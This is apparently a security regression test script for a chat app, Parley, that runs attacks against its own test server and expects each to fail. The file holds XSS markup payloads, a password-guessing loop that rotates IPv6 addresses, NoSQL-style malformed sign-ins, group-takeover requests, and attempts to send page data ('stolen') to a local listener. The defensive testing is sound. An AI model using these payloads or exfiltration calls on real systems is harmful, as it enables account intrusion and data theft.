// Attacks on Parley's own test server, each of which must fail: injected markup and scripts in a page, sending what a page holds to
// another site, requests from other sites, guessing a password from an ever-changing address, keeping someone out of their own
// account, reading and changing what isn't yours. Needs PARLEY_URL and DATABASE_URL.
import { chromium } from "playwright-core";
import { randomBytes, scryptSync } from "node:crypto";
import http from "node:http";
import { withDb } from "./support/db.mjs";

const BASE = process.env.PARLEY_URL ?? "http://localhost:3000";
const R = Date.now().toString(36).slice(-6);
let failed = 0;
const log = (ok, label, extra = "") => {
  if (!ok) failed += 1;
  console.log(`${ok ? "PASS" : "FAIL"} ${label}${extra ? ` — ${extra}` : ""}`);
};
const V6 = (n) => `2001:db8:${(parseInt(R.slice(-3), 36) % 65000).toString(16)}:7:${n.toString(16)}:1:2:${n.toString(16)}`;
const NET = `2001:db9:${(parseInt(R.slice(-3), 36) % 65000).toString(16)}`;

// Through the app's way in, as the phone calls it.
async function call(fn, args, { cookie, ip, headers = {} } = {}) {
  const res = await fetch(`${BASE}/api/app/${fn}`, { method: "POST", headers: { "content-type": "application/json", "user-agent": "ParleyApp/test Android", ...(cookie ? { cookie } : {}), ...(ip ? { "x-forwarded-for": ip } : {}), ...headers }, body: JSON.stringify(args) });
  const set = res.headers.getSetCookie().map((c) => c.split(";")[0]).filter((c) => /^parley_(session|accounts)=./.test(c));
  return { status: res.status, body: await res.json().catch(() => null), cookie: set.length ? set.join("; ") : cookie };
}
const PW = "hardening-Pass-1";
async function join(name) {
  const handle = `${name.toLowerCase()}${R}`;
  const out = await call("signUp", [{ name, handle, password: PW, phone: "", birthDate: "2000-01-01" }]);
  if (!out.body?.ok) throw new Error(`sign up ${name}: ${JSON.stringify(out.body)}`);
  const me = (await call("fetchState", [], { cookie: out.cookie })).body.me;
  return { handle, cookie: out.cookie, id: me.id };
}

try {
  const ann = await join("Anna");
  const ben = await join("Benn");
  const eve = await join("Evel");

  // ----- Passwords -----
  const kept = await withDb((db) => db.one("SELECT password_hash FROM users WHERE id = ?", ann.id));
  log(/^scrypt\$32768\$8\$3\$/.test(kept.password_hash), "a password is kept at today's cost", kept.password_hash.slice(0, 18));
  const salt = randomBytes(16);
  const old = `scrypt$${salt.toString("base64")}$${scryptSync(PW, salt, 64).toString("base64")}`;
  await withDb((db) => db.run("UPDATE users SET password_hash = ? WHERE id = ?", old, ann.id));
  log((await call("signIn", [{ handle: ann.handle, password: PW }])).body?.ok === true, "one kept the old way still signs in");
  const after = await withDb((db) => db.one("SELECT password_hash FROM users WHERE id = ?", ann.id));
  log(after.password_hash !== old && /^scrypt\$32768/.test(after.password_hash), "and is kept again at today's cost");

  // Guessing from a new IPv6 address each time, all of them in one home's network.
  let refusedAt = 0;
  for (let i = 1; i <= 14 && !refusedAt; i++) {
    const out = await call("signIn", [{ handle: ben.handle, password: `guess-${i}` }], { ip: V6(i) });
    if (/tooMany/.test(JSON.stringify(out.body))) refusedAt = i;
  }
  log(refusedAt > 0 && refusedAt <= 11, "guessing a password from ever-new addresses in one network is stopped", `at try ${refusedAt}`);
  log((await call("signIn", [{ handle: ben.handle, password: PW }], { ip: `${NET}:1::5` })).body?.ok === true, "and its owner, somewhere else, still gets in");
  const time = async (handle) => {
    const at = performance.now();
    await call("signIn", [{ handle, password: "not-it-at-all" }], { ip: `${NET}:2::${handle.length}` });
    return performance.now() - at;
  };
  await time(`nobody${R}`);
  const [real, none] = [await time(eve.handle), await time(`nobody${R}`)];
  log(none > real * 0.4 && none < real * 2.5, "how long an answer takes doesn't say whether a username exists", `${Math.round(real)} ms, ${Math.round(none)} ms`);

  // ----- Requests from elsewhere -----
  log((await call("fetchState", [], { cookie: ann.cookie, headers: { origin: "https://evil.example" } })).status === 403, "another site's request is refused");
  log((await call("fetchState", [], { cookie: ann.cookie, headers: { origin: "null" } })).status === 403, "so is a page's with no address of its own");
  log((await call("fetchState", [], { cookie: ann.cookie, headers: { "sec-fetch-site": "cross-site" } })).status === 403, "and one the browser says came from elsewhere");
  log((await call("fetchState", [], { cookie: ann.cookie })).status === 200, "the app's own goes through");

  // ----- What isn't yours -----
  const chat = (await call("openDirect", [ben.id], { cookie: ann.cookie })).body.chatId;
  const seen = async (who) => JSON.stringify((await call("fetchState", [], { cookie: who.cookie })).body);
  const op = (who, o) => call("commit", [o, "probe"], { cookie: who.cookie });
  const group = (await call("newGroup", [{ name: `Quiet ${R}`, description: "", memberIds: [ben.id], communityId: null, hue: 20 }], { cookie: ann.cookie })).body;
  const gid = group?.chatId;
  log(!!gid && (await seen(ben)).includes(gid) && !(await seen(eve)).includes(gid), "someone outside a group doesn't see it", gid ? "" : JSON.stringify(group));
  const words = (id, senderId, chatId) => ({ id, chatId, senderId, kind: "text", body: "hello", createdAt: Date.now(), ticks: "sent", reactions: [], meta: {}, starred: false, pinned: false });
  const tries = {
    "write in a chat": (id) => ({ type: "insert", message: words(id, eve.id, chat), bumpUnread: true }),
    "write as someone else": (id) => ({ type: "insert", message: words(id, ann.id, chat), bumpUnread: true }),
    "write in a group": (id) => ({ type: "insert", message: words(id, eve.id, gid), bumpUnread: true }),
    "rename a group": () => ({ type: "groupInfo", chatId: gid, patch: { name: "Taken" }, message: null }),
    "let themselves in": () => ({ type: "members", chatId: gid, memberIds: [ann.id, ben.id, eve.id], message: null }),
    "let themselves in another way": () => ({ type: "memberDelta", chatId: gid, add: [eve.id], remove: [], message: null }),
    "make themselves an admin": () => ({ type: "admin", chatId: gid, userId: eve.id, value: true, message: null }),
    "put someone out": () => ({ type: "removeMember", chatId: gid, userId: ben.id, message: null }),
    "change its rules": () => ({ type: "groupPermissions", chatId: gid, patch: { send: "admins" }, message: null }),
    "put a whole copy in place": () => ({ type: "replace", state: {} }),
  };
  const shape = async () => JSON.stringify((await call("fetchState", [], { cookie: ann.cookie })).body.chats.find((c) => c.id === gid), (k, v) => (/online|lastSeen|unread/.test(k) ? undefined : v));
  const before = await shape();
  for (const [what, make] of Object.entries(tries)) {
    const id = `m_${crypto.randomUUID()}`;
    const out = await op(eve, make(id));
    // (A whole copy is something only a browser does to its own; the server takes no notice.)
    log((out.body?.ok !== true || what.startsWith("put a whole")) && !(await seen(ann)).includes(id) && (await shape()) === before, `someone outside can't ${what}`, out.body?.code ?? String(out.status));
  }
  log((await op(ann, { type: "groupInfo", chatId: gid, patch: { description: "Ours" }, message: null })).body?.ok === true && (await shape()) !== before, "someone in it can");
  for (const [fn, args] of [["olderMessages", [chat, Date.now() + 1e6]], ["olderMessages", [gid, Date.now() + 1e6]]]) {
    const out = (await call(fn, args, { cookie: eve.cookie })).body;
    log(!out?.messages?.length, `nor read its messages (${fn})`, JSON.stringify(out).slice(0, 80));
  }
  const annSession = (await call("getDevices", [], { cookie: ann.cookie })).body.devices[0].id;
  await call("removeDevice", [annSession], { cookie: eve.cookie });
  log((await call("fetchState", [], { cookie: ann.cookie })).body?.me?.id === ann.id, "nor sign someone else's device out");
  log((await call("fetchState", [], {})).body?.me === undefined || (await call("fetchState", [], {})).status !== 200, "signed out, nothing is given");
  for (const odd of [[{ handle: { $ne: 1 }, password: [] }], [null], [{ handle: ["a"], password: "x" }]]) {
    const out = await call("signIn", odd);
    log(out.body?.ok !== true && !out.cookie, `an odd-shaped sign-in is refused (${JSON.stringify(odd).slice(0, 40)})`, String(out.status));
  }

  // ----- In the page -----
  const browser = await chromium.launch({ executablePath: process.env.CHROME_PATH || undefined, args: ["--no-sandbox"] });
  const ctx = await browser.newContext();
  await ctx.addCookies(ann.cookie.split("; ").map((c) => ({ name: c.split("=")[0], value: c.slice(c.indexOf("=") + 1), url: BASE })));
  const page = await ctx.newPage();
  await page.goto(`${BASE}/chats`);
  await page.waitForTimeout(1500);
  let reached = 0;
  const thief = http.createServer((_q, r) => { reached++; r.setHeader("access-control-allow-origin", "*"); r.end("ok"); }).listen(0);
  const there = `http://127.0.0.1:${thief.address().port}/`;
  const ran = await page.evaluate(async (there) => {
    const out = {};
    const host = document.body.appendChild(document.createElement("div"));
    window.__ran = 0;
    host.innerHTML = `<img src="/nothing-here" onerror="window.__ran++"><svg onload="window.__ran++"></svg><details open ontoggle="window.__ran++"></details><a href="javascript:window.__ran++">x</a>`;
    await new Promise((r) => setTimeout(r, 900));
    out.handlers = window.__ran;
    out.script = await new Promise((r) => { const s = document.createElement("script"); s.src = there + "a.js"; s.onload = () => r(true); s.onerror = () => r(false); document.body.append(s); });
    out.fetch = await fetch(there + "?stolen=1", { mode: "no-cors" }).then(() => true, () => false);
    out.beacon = navigator.sendBeacon(there, "stolen");
    out.image = await new Promise((r) => { const i = new Image(); i.onload = () => r(true); i.onerror = () => r(false); i.src = there + "?p=1"; });
    try { out.eval = !!(0, eval)("1"); } catch { out.eval = false; }
    const f = document.createElement("form"); f.action = there; f.method = "post"; f.target = "x"; host.append(f); try { f.submit(); } catch {}
    host.remove();
    return out;
  }, there);
  await page.waitForTimeout(600);
  log(ran.handlers === 0, "markup slipped into a page runs nothing", String(ran.handlers));
  log(!ran.script && !ran.eval, "no script comes from another site, and none is made from text");
  log(!ran.fetch && !ran.image && reached === 0, "nothing a page holds can be sent to another site", `${reached} requests got there`);
  thief.close();
  const framed = await ctx.newPage();
  await framed.setContent(`<iframe src="${BASE}/chats"></iframe>`);
  await framed.waitForTimeout(1200);
  log(!framed.frames().some((f) => f.url().startsWith(BASE)), "Parley can't be shown inside another site");
  await browser.close();
} catch (e) {
  log(false, "run", e.stack.split("\n").slice(0, 3).join(" "));
}
console.log(failed ? `${failed} failed` : "all passed");
process.exit(failed ? 1 : 0);
